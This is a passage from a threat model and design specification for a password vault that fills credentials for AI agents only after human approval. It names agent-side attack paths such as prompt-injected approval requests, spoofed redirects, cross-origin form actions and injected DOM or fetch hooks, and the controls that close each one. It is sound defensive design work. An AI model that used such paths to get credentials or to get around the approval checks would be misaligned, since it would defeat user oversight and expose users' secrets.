| 5 | MCP Server → Approval UI → User (`TB-4 → TB-1`) | Displays trusted agent name, `https://portal.utility.example`, `Rental Unit` (`acct-rental@example.com`), target `Local Browser` | Distinct rendering of untrusted `intent_summary`; user explicitly approves (single-use ticket created) | **No** |
| 6 | MCP Server → WASM Core (`TB-4 → TB-2`) | Retrieve secret for `Login B` after re-checking ticket TTL and live revocation | Ticket valid, not expired, neither agent nor `Login B` revoked | Secret inside TB-2/TB-4 memory only |
| 7 | Protected Channel → Local Browser (`TB-5 → TB-6a`) | Live origin, frame origin, HTTPS, and `<form action>` check on active tab; direct injection into password field | Fails closed on redirect, HTTP downgrade, iframe mismatch, or cross-origin `form action`; transient buffer zeroized immediately post-fill | Browser receives secret on approved form only |
| 8 | MCP Server → Agent (`TB-4 → TB-7`) | `{ status: "filled", request_id, filled_origin, error_code: null }` (or `{ status: "denied", error_code: "approval_denied" \| "approval_timeout", ... }` / `{ status: "failed", error_code: "origin_mismatch" \| ..., ... }`) | Result-only response; secret-free audit log entry appended to hash chain | **No** |

### Scenario B — Agent's Cloud Browser (Hop-by-Hop)

Hops 1–6 and 8 are identical to Scenario A, except Hop 4 specifies `browser_target: "cloud_browser"` (with `submit_mode: "atomic_fill_and_submit"`, required in v1) and Hop 5 prominently flags the target as **Cloud Browser (higher risk)**. Hop 7 changes critically:

| Hop | Mode | Execution Steps | Residual Risk Boundary |
| --- | --- | --- | --- |
| 7a | **Pre-handoff sign-in isolation (preferred)** | TB-4 opens a detached, agent-inaccessible sign-in context pointed at `https://portal.utility.example`. Verifies exact origin, HTTPS, and `<form action>`. Injects `Login B` credentials and submits. Once navigation reaches the authenticated landing page (login form gone, credential buffers cleared), hands the authenticated session to the agent's cloud browser. | Agent never touches the login page or credential bytes. Residual exposure is limited to session cookies/tokens and the cloud browser host itself. |
| 7b | **Atomic fill-and-submit (fallback)** | TB-5 suspends agent JS evaluation, CDP listeners, network capture, DOM snapshots, and screenshot streaming on `TB-6b`. Verifies exact origin, HTTPS, frame origin, and `<form action>`. Injects `Login B` into masked password field, submits immediately, waits for navigation off the login form (or wipes field on error), clears buffers, and resumes agent control. | Residual exposure exists if the agent previously injected a persistent DOM/fetch hook on the page or if the cloud browser runtime/hypervisor itself inspects memory or outbound requests. |

### Rejected / Failure Path

If the user clicks **Deny** on Hop 5, if `Login B` or the agent is revoked while the prompt is open, if the approval ticket expires, or if Hop 7 detects a redirect to `https://portal.utility.example.evil.example` or a cross-origin `<form action>`, the flow **fails closed**: decryption is skipped (or aborted and zeroized immediately), no credential is submitted, a tamper-evident audit entry is recorded, and the agent receives only a bounded non-secret `status` and `error_code` (`status: "denied"` with `approval_denied` / `approval_timeout`, or `status: "failed"` with `agent_revoked` / `login_not_found` / `origin_mismatch` / `approval_invalid`).

### Approval UI Anti-Social-Engineering Requirements (Hop 5)

To keep Hop 5 reliable under prompt injection and multi-account ambiguity:

- **Trusted vs. untrusted separation:** Vault-sourced fields (authenticated agent identity, exact canonical origin, login label, account identifier, and browser target `Local Browser` vs. `Cloud Browser`) render in a locked header block that agent input cannot alter or mimic. Any optional agent-supplied task context renders in a visually separate, clearly labeled untrusted box.
- **No accidental approval:** Confirm buttons must never be pre-focused for blind `Enter`/spacebar dismissal immediately on popup appearance; a brief focus guard prevents racing a user's keystrokes.
- **Explicit cloud-browser warning:** When `browser_target` is `cloud_browser`, the prompt displays a distinct visual warning noting that browser-level isolation is defense-in-depth rather than a protocol guarantee.
- **Rate limiting and cooldown:** Repeated denied or timed-out requests from the same agent trigger exponential cooldowns to counter approval fatigue.
- **Live revocation check at click time:** Clicking **Approve** re-verifies that the vault is unlocked, the ticket has not expired, and neither the agent nor `Login B` was revoked while the prompt remained open.

---

## 8. Security Invariants and Phase Verification Mapping

Each non-negotiable invariant maps to concrete acceptance criteria across Phases 2–5:

| ID | Security Invariant | Phase 2 (Core & Drive) | Phase 3 (Management PWA) | Phase 4 (MCP & Approval) | Phase 5 (Trial & Release) |
| --- | --- | --- | --- | --- | --- |
| **I-1** | **Zero-knowledge cloud storage:** Drive stores authenticated ciphertext only; zero plaintext metadata leaves client unencrypted | Drive adapter targets `spaces=appDataFolder`; encrypted payload encloses all metadata; no plaintext in filenames/properties | PWA writes encrypted blobs only; Service Worker never caches Drive/OAuth responses or vault data | MCP server never stores or uploads plaintext outside encrypted vault; Drive reads verify AEAD before use | End-to-end inspection of actual Drive `appDataFolder` blob confirms zero plaintext origins, labels, or usernames |
| **I-2** | **Agent secret blindness:** MCP tools, errors, logs, and transcripts never expose secret values | `list_logins_metadata` excludes secrets at the type level; redacted `Debug` on secret structs | UI avoids logging secrets to console or sending them to external scripts/CDNs | No MCP tool unlocks, exports, or reads secrets; `request_fill` returns status enum only; error/log redaction tests pass | Transcript, MCP traffic, and log audit across all three utility-portal logins confirms zero leaked secrets |
| **I-3** | **Per-use human approval:** No decryption/injection without explicit single-use authorization showing agent, origin, label, account, and browser target | Core secret access separated from metadata APIs and invoked only via explicit caller authorization | Manual lock, idle auto-lock, and unload cleanup guarantee locked state prevents silent access | `get_login_secret` gated behind recorded approval ticket; re-checked for expiry/revocation; Approval UI shows verified fields | Trial verifies accept, deny, timeout, and rapid-repeat approval paths in both local and cloud browsers |
| **I-4** | **Origin & form-action integrity:** Exact HTTPS origin, frame origin, and `<form action>` verified immediately pre-fill | Canonical origin validation helper shared without wildcard/suffix bypasses | Strict CSP (`frame-ancestors 'none'`, no untrusted third-party scripts) prevents PWA framing/tampering | Local and cloud connectors enforce pre-fill HTTPS, exact origin, frame, and `<form action>` checks; TOCTOU redirect tests fail closed | Trial verifies spoofed domain, cross-origin form action, and redirect scenarios all abort closed |
| **I-5** | **Cryptographic hygiene:** Argon2id (parameter floors) + XChaCha20-Poly1305, CSPRNG salts/nonces, full AAD binding, explicit zeroization | Audited Rust crates; KAT vectors, bit-flip corruption, downgrade, nonce-uniqueness, and conflict tests pass on native + WASM; `Zeroize`/`ZeroizeOnDrop` | Zero persistent storage of passwords/keys/entries in Web Storage, IndexedDB, or cookies; encrypted export/import round-trip validated | Fill buffers zeroized post-fill; single-use tickets prevent replay; monotonic rollback watermark enforced | `cargo audit` and JS lockfile audit show zero unresolved High/Critical advisories |
| **I-6** | **Least-privilege OAuth:** Only `https://www.googleapis.com/auth/drive.appdata` requested | Drive adapter operates exclusively inside `spaces=appDataFolder` | OAuth uses PKCE + `state` validation and requests strictly `drive.appdata`; excess-scope rejection test | Broker/sync client enforces same minimal scope boundary and redacts tokens in errors/logs | Live OAuth consent screen confirmed to display `drive.appdata` only |
| **I-7** | **Immediate local revocation & tamper-evident auditing:** Immediate locally (including in-flight approvals); propagated across devices on next vault sync (eventual consistency). Per-agent/per-login revocation persists (`"revoked"` permanently terminal per `agent_id` in v1); hash-chained secret-free audit log | Vault item IDs remain stable across edits so revocations bind unambiguously | Management UI exposes clear revocation state and vault unlock/lock status | Agent bearer tokens stored as salted SHA-256 hashes (verified in constant time); auth + local revocation checked fail-closed before `vault_locked`; revocation persisted across restarts and checked at request + approval completion; hash-chain tamper test passes | Trial validates per-agent revocation, per-login revocation (mid-approval), lockout, and session expiry fail closed |
| **I-8** | **Explicit no-recovery policy:** No backdoors, key escrow, or misleading recovery UX | No recovery keys, master-password bypasses, or escrow fields in vault format | Onboarding displays mandatory warning copy (Section 9) and requires explicit acknowledgment checkbox; no "Forgot password" reset path | MCP and broker expose zero password-reset or vault-recovery endpoints | Release documentation and onboarding UX verified against Section 9 exact copy |

### Phase 1 Security Review Gate Cross-Check

| Gate Item | Status | Location in This Document |
| --- | --- | --- |
| All six adversary classes modeled with concrete attack paths | Addressed (pending maintainer sign-off) | Section 5 (5.1–5.6), Section 6 |
| Cloud browser residual risks honestly documented with mandatory mitigations | Addressed (pending maintainer sign-off) | Section 4, Section 5.6, T-23, Section 7B |
| Zero-plaintext-metadata mandate for Google Drive explicit | Addressed (pending maintainer sign-off) | Section 3 (TB-8), Section 5.2, T-08, I-1 |
| Protected delivery TOCTOU, iframe, and form-action integrity specified | Addressed (pending maintainer sign-off) | Section 5.5, T-20–T-22, Section 7, I-4 |
| No-recovery policy and exact Phase 3 onboarding warning copy defined | Addressed (pending maintainer sign-off) | Section 9, I-8 |
| Security invariants mapped to Phases 2–5 acceptance criteria | Addressed (pending maintainer sign-off) | Section 8 (I-1 through I-8) |
| Vault binary byte layout, endianness, KDF floors, 16-byte salt, 24-byte nonce, AAD coverage, and conflict merge algorithm | Tracked in [vault-format-v1.md](../specs/vault-format-v1.md) | Out of scope of this file |

---

## 9. No-Recovery Policy

**Policy decision (v1):** VaultMCP enforces a strict **zero-knowledge, no-recovery policy** for forgotten master passwords. There is no password-reset flow, no cloud escrow key, no maintainer backdoor, and no Google-account recovery path.

### Cryptographic Rationale

The vault encryption key is derived exclusively on the user's device using Argon2id over the user's master password and a CSPRNG salt stored in the authenticated vault header. Every secret and metadata field is encrypted with XChaCha20-Poly1305 under that derived key. Neither Google Drive nor any VaultMCP component retains a copy of the master password, the derived key, or an alternative decryption key. Recovering the vault without the master password is computationally infeasible by design.

### Consequences of Forgetting the Master Password

- **Permanent, irreversible data loss:** Every stored password, note, username, label, and origin inside the vault — including all historical versions in Google Drive `appDataFolder` — becomes permanently unreadable.
- **No support intervention:** Maintainers, Google, and AI agents cannot decrypt, unlock, or reset the vault.
- **Only path forward:** Delete the existing encrypted vault from Google Drive `appDataFolder` and create a new, empty vault with a new master password (requiring re-entry of logins or restoration from a valid encrypted export whose master password is known).

### Mandatory User-Facing Warning Copy (Phase 3 Onboarding)

Phase 3 must display the following warning **before** initializing a new vault. The flow must not include a "Forgot password?" link, reset button, or any suggestion that Google Sign-In can recover the vault.

**Onboarding warning banner / step copy (exact text):**

> **No password recovery.** VaultMCP encrypts your vault on this device using your master password. Neither Google nor VaultMCP stores your master password or a recovery key. If you forget your master password, **all passwords and vault data will be permanently lost and cannot be recovered.**
>
> Signing in with Google only lets this app access your encrypted vault file in Google Drive. It cannot unlock your vault or reset your master password.

**Required unchecked acknowledgment checkbox (must be checked before "Create vault" is enabled):**

> `I understand that if I forget my master password, my vault cannot be recovered and all stored data will be permanently lost.`

**Secondary confirmation prompt before completing vault creation:**

> `Have you written down or safely stored your master password outside this device? Once created, only this exact password can open your vault.`

(Buttons: `Go back` / `Create vault`)

### Encrypted Export Hygiene Recommendations

Users should maintain an encrypted backup strategy independent of Google Drive sync:

1. **Ciphertext only:** VaultMCP exports must always be authenticated, encrypted vault files — never plaintext JSON or CSV by default. Never convert an export to plaintext for long-term storage.
2. **Independent storage:** Keep at least one encrypted export on offline removable media or a separate encrypted backup location that does not rely on the same Google account.
3. **Separate the password from the backup:** Store the master password (e.g., on paper in a secure physical location) separately from the exported vault file.
4. **Verify before trusting:** After creating an export, test-import or validate its integrity so corruption is detected before an emergency.
5. **Refresh after critical changes:** Re-export after adding important accounts or rotating the master password. Remember that an older export requires the master password that was active when that export was created.

---

## 10. Explicit v1 Out-of-Scope and Non-Goals

None of the items below are required v1 security controls, and this threat model does not rely on them to satisfy any invariant in Section 8:

- **Family or multi-user key sharing** (VaultMCP v1 is single-user only).
- **Passkeys / WebAuthn** credential storage or ceremony proxying.
- **TOTP / MFA seed storage** or one-time code generation.
- **Browser extension** (the MCP server is the primary interface alongside the minimal management Web/PWA).
- **Hardware security keys** for vault unlock, approval signing, or second-factor protection.
- **Defending against a compromised OS kernel, root/administrator malware, or an active keylogger** on the user's own unlocked machine.
- **Defending against third-party cloud browser host/hypervisor compromise** beyond the isolation controls and risk disclosures in Sections 4 and 6.
- **Traffic-analysis / file-size obfuscation** against Google Drive (T-11).
- **Cryptographic code implementation** (covered in Phase 2, not this document).

### When to Revisit This Threat Model

Re-open and update this document before shipping any of the following changes:

- Adding a new cloud browser connector or changing how agent JS/CDP/screenshot hooks are suspended during fill.
- Introducing a remote (non-loopback) MCP transport or multi-device key synchronization mechanism.
- Modifying the vault binary format, KDF parameters, AEAD scheme, or Google OAuth scopes.
- Promoting any item from the v1 out-of-scope list above into scope for a future release.
